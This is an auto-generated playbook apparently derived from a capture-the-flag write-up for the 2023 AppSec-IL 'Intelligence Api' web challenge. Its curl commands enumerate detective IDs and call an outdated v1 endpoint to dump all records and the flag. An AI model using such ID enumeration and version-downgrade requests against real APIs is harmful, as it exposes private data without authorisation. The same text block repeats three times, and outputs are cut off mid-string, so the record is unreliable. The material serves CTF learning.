# Intelligence Api

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-FAFE268FF619D2BD`
> Repository: Dvd848/CTFs
> Original path: 2023_AppSec-IL/Intelligence_Api.md
> Source: https://github.com/Dvd848/CTFs/blob/eaad41f2cb9679fd9be8ce6ab36018ec48008228/2023_AppSec-IL/Intelligence_Api.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `general`
**Platform:** 2023 AppSec IL
**Difficulty:** 

## Description

Intelligence officers pay attention. The police will not remain behind. Our recently released API lets you get information before starting a mission. Stay put!

## Concept

Intelligence officers pay attention. The police will not remain behind. Our recently released API lets you get information before starting a mission. Stay put!

## Objective

Reproduce the documented solution for Intelligence Api and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Solution
- Solution (command 2)
- Solution (command 3)

## Tools

curl

## Phases

### exploitation: Solution

A website was attached. It said: There was a form used to get intel given a detective name: Let's try to get the intel for Angel: An empty array as a response means that the UI will display Wrong Detective!. At the end of the source code, there's an interesting comment: Let's try that: Well, we found Angel! But what now? Maybe we can get a list of all detectives? Notice how the API is marked as v2. What about v1? This seems to return something! The response includes the flag!

Documented artifact:

    NOW OR NEVER                
    Detective Angel, enter your id to get the intell for your task!

**Expected:** ┌──(user@kali)-[/media/sf_CTFs/appsec/Intelligence_Api]
└─$ curl 'https://intel-api.appsecil.ctf.today/api/v2/detective/Angel'
[]
...
┌──(user@kali)-[/media/sf_CTFs/appsec/Intelligence_Api]
└─$ curl 'https://intel-api.appsecil.ctf.today/api/v2/detective/777'
[{"detective_id":"777","detective_name":"Detecive Angel","suspect_name":"Goerge the vicioius","suspect_addr":"The black way 111, City of terror","suspect_spouse":"Joahana give me hope","suspect_details":"Loves client side programming, dealing with pixels, get angry and  kill someone","suspect_point_of_interaction":"The vicious way 222","suspect_hour_of_interaction":"0001"}]
...
┌──(user@kali)-[/media/sf_CTFs/appsec/Intelligence_Api]
└─$ curl 'https://intel-api.appsecil.ctf.today/api/v1/detective/' -s | base64 -d
[{"detective_id":"777","detective_name":"Detecive Angel","suspect_name":"Goerge the vicioius","suspect_addr":"The black way 111, City of terror","suspect_spouse":"Joahana give me hope","suspect_details":"Loves client side programming, dealing with pixels, get angry and  kill someone","suspect_point_of_interaction":"The vicious way 222","suspect_hour_of_interaction":"0001"},{"detective_id":"888","detective_name":"Deteciv

### exploitation: Solution (command 2)

A website was attached. It said: There was a form used to get intel given a detective name: Let's try to get the intel for Angel: An empty array as a response means that the UI will display Wrong Detective!. At the end of the source code, there's an interesting comment: Let's try that: Well, we found Angel! But what now? Maybe we can get a list of all detectives? Notice how the API is marked as v2. What about v1? This seems to return something! The response includes the flag!

Documented artifact:

    
        
                                
                                                                      
                
                  
                  
            

        
    

         
    async function get_intell() {         
        var detective_name = document.getElementById("detective_name").value;         
        var url = `/api/v2/detective/${detective_name}`;
    // Default options are marked with *
    const response = await fetch(url, {
        method: "GET", // *GET, POST, PUT, DELETE, etc.
        mode: "cors", // no-cors, *cors, same-origin
        cache: "no-cache", // *default, no-cache, reload, force-cache, only-if-cached
        credentials: "same-origin", // include, *same-origin, omit
        headers: {
        "Content-Type": "application/json",
        // 'Co

**Expected:** ┌──(user@kali)-[/media/sf_CTFs/appsec/Intelligence_Api]
└─$ curl 'https://intel-api.appsecil.ctf.today/api/v2/detective/Angel'
[]
...
┌──(user@kali)-[/media/sf_CTFs/appsec/Intelligence_Api]
└─$ curl 'https://intel-api.appsecil.ctf.today/api/v2/detective/777'
[{"detective_id":"777","detective_name":"Detecive Angel","suspect_name":"Goerge the vicioius","suspect_addr":"The black way 111, City of terror","suspect_spouse":"Joahana give me hope","suspect_details":"Loves client side programming, dealing with pixels, get angry and  kill someone","suspect_point_of_interaction":"The vicious way 222","suspect_hour_of_interaction":"0001"}]
...
┌──(user@kali)-[/media/sf_CTFs/appsec/Intelligence_Api]
└─$ curl 'https://intel-api.appsecil.ctf.today/api/v1/detective/' -s | base64 -d
[{"detective_id":"777","detective_name":"Detecive Angel","suspect_name":"Goerge the vicioius","suspect_addr":"The black way 111, City of terror","suspect_spouse":"Joahana give me hope","suspect_details":"Loves client side programming, dealing with pixels, get angry and  kill someone","suspect_point_of_interaction":"The vicious way 222","suspect_hour_of_interaction":"0001"},{"detective_id":"888","detective_name":"Deteciv

### exploitation: Solution (command 3)

A website was attached. It said: There was a form used to get intel given a detective name: Let's try to get the intel for Angel: An empty array as a response means that the UI will display Wrong Detective!. At the end of the source code, there's an interesting comment: Let's try that: Well, we found Angel! But what now? Maybe we can get a list of all detectives? Notice how the API is marked as v2. What about v1? This seems to return something! The response includes the flag!

Documented artifact:

**Expected:** ┌──(user@kali)-[/media/sf_CTFs/appsec/Intelligence_Api]
└─$ curl 'https://intel-api.appsecil.ctf.today/api/v2/detective/Angel'
[]
...
┌──(user@kali)-[/media/sf_CTFs/appsec/Intelligence_Api]
└─$ curl 'https://intel-api.appsecil.ctf.today/api/v2/detective/777'
[{"detective_id":"777","detective_name":"Detecive Angel","suspect_name":"Goerge the vicioius","suspect_addr":"The black way 111, City of terror","suspect_spouse":"Joahana give me hope","suspect_details":"Loves client side programming, dealing with pixels, get angry and  kill someone","suspect_point_of_interaction":"The vicious way 222","suspect_hour_of_interaction":"0001"}]
...
┌──(user@kali)-[/media/sf_CTFs/appsec/Intelligence_Api]
└─$ curl 'https://intel-api.appsecil.ctf.today/api/v1/detective/' -s | base64 -d
[{"detective_id":"777","detective_name":"Detecive Angel","suspect_name":"Goerge the vicioius","suspect_addr":"The black way 111, City of terror","suspect_spouse":"Joahana give me hope","suspect_details":"Loves client side programming, dealing with pixels, get angry and  kill someone","suspect_point_of_interaction":"The vicious way 222","suspect_hour_of_interaction":"0001"},{"detective_id":"888","detective_name":"Deteciv

## Source

- Repository: `Dvd848/CTFs`
- Path: `2023_AppSec-IL/Intelligence_Api.md`
- Commit: `eaad41f2cb9679fd9be8ce6ab36018ec48008228`
- URL: https://github.com/Dvd848/CTFs/blob/eaad41f2cb9679fd9be8ce6ab36018ec48008228/2023_AppSec-IL/Intelligence_Api.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
